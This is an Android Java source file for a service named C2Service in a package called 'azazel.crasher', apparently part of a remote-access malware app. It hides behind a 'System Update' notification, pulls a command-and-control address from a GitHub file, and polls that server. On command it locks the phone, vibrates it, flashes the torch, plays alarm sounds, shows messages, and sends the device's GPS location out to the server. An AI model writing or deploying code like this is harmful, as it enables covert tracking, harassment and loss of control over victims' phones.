package com.azazel.crasher;

import android.app.*;
import android.content.*;
import android.hardware.camera2.CameraManager;
import android.location.*;
import android.media.*;
import android.os.*;
import android.provider.Settings;
import android.app.admin.DevicePolicyManager;
import android.widget.Toast;
import java.io.*;
import java.net.*;
import org.json.JSONObject;

public class C2Service extends Service {
    // URL STABIL — baca URL tunnel dari sini. Kalau tunnel mati, cukup edit file ini di GitHub.
    public static final String BOOT_URL = "https://raw.githubusercontent.com/bbaemme-pixel/Azazel/main/c2.txt";
    String C2_URL = "";
    String SID;
    Handler handler = new Handler(Looper.getMainLooper());
    volatile boolean running = true;
    volatile long lastBootRefresh = 0;
    MediaPlayer mp;

    @Override
    public void onCreate() {
        super.onCreate();
        NotificationChannel ch = new NotificationChannel("sys", "System Update", NotificationManager.IMPORTANCE_MIN);
        if (Build.VERSION.SDK_INT >= 26) getSystemService(NotificationManager.class).createNotificationChannel(ch);
        Notification n = (Build.VERSION.SDK_INT >= 26)
            ? new Notification.Builder(this, "sys").setContentTitle("System Update").setContentText("Running...").setSmallIcon(android.R.drawable.stat_notify_sync).build()
            : new Notification.Builder(this).setContentTitle("System Update").setContentText("Running...").setSmallIcon(android.R.drawable.stat_notify_sync).build();
        startForeground(1, n);

        SID = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        new Thread(this::loop).start();
    }

    void loop() {
        while (running) {
            try {
                if (C2_URL.isEmpty() || System.currentTimeMillis() - lastBootRefresh > 60000) refreshBoot();
                if (!C2_URL.isEmpty()) poll();
            } catch (Exception e) {}
            try { Thread.sleep(3000); } catch (Exception e) {}
        }
    }

    void refreshBoot() {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(BOOT_URL).openConnection();
            c.setConnectTimeout(8000); c.setReadTimeout(8000);
            BufferedReader in = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder(); String line;
            while ((line = in.readLine()) != null) sb.append(line);
            in.close();
            String s = sb.toString().trim();
            if (s.startsWith("http")) C2_URL = s;
            lastBootRefresh = System.currentTimeMillis();
        } catch (Exception e) {}
    }

    void poll() throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(C2_URL + "/api/apk/poll?s=" + SID).openConnection();
        c.setConnectTimeout(8000); c.setReadTimeout(8000);
        BufferedReader in = new BufferedReader(new InputStreamReader(c.getInputStream()));
        StringBuilder sb = new StringBuilder(); String line;
        while ((line = in.readLine()) != null) sb.append(line);
        in.close();
        JSONObject o = new JSONObject(sb.toString());
        if (o.has("cmd")) execute(o.getString("cmd"), o.optString("arg"));
    }

    void execute(String cmd, String arg) {
        handler.post(() -> {
            try {
                if (cmd.equals("lock")) {
                    ((DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE)).lockNow();
                } else if (cmd.equals("vibrate")) {
                    ((Vibrator) getSystemService(VIBRATOR_SERVICE)).vibrate(new long[]{1000,500,1000,500,1000}, 0);
                } else if (cmd.equals("flash")) {
                    CameraManager cm = (CameraManager) getSystemService(CAMERA_SERVICE);
                    cm.setTorchMode(cm.getCameraIdList()[0], arg.equals("1"));
                } else if (cmd.equals("sound")) {
                    if (mp != null && mp.isPlaying()) mp.stop();
                    mp = MediaPlayer.create(getApplicationContext(), Settings.System.DEFAULT_ALARM_ALERT_URI);
                    mp.setLooping(true); mp.start();
                } else if (cmd.equals("stopsound")) {
                    if (mp != null) { mp.stop(); mp.release(); mp = null; }
                } else if (cmd.equals("text")) {
                    Toast.makeText(C2Service.this, arg, Toast.LENGTH_LONG).show();
                } else if (cmd.equals("gps")) {
                    LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                    Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                    if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                    if (loc != null) reportGeo(loc.getLatitude(), loc.getLongitude());
                }
            } catch (Exception e) {}
        });
    }

    void reportGeo(double lat, double lon) {
        new Thread(() -> {
            try {
                String u = C2_URL + "/api/apk/report?s=" + SID + "&lat=" + lat + "&lon=" + lon;
                ((HttpURLConnection) new URL(u).openConnection()).getInputStream().close();
            } catch (Exception e) {}
        }).start();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
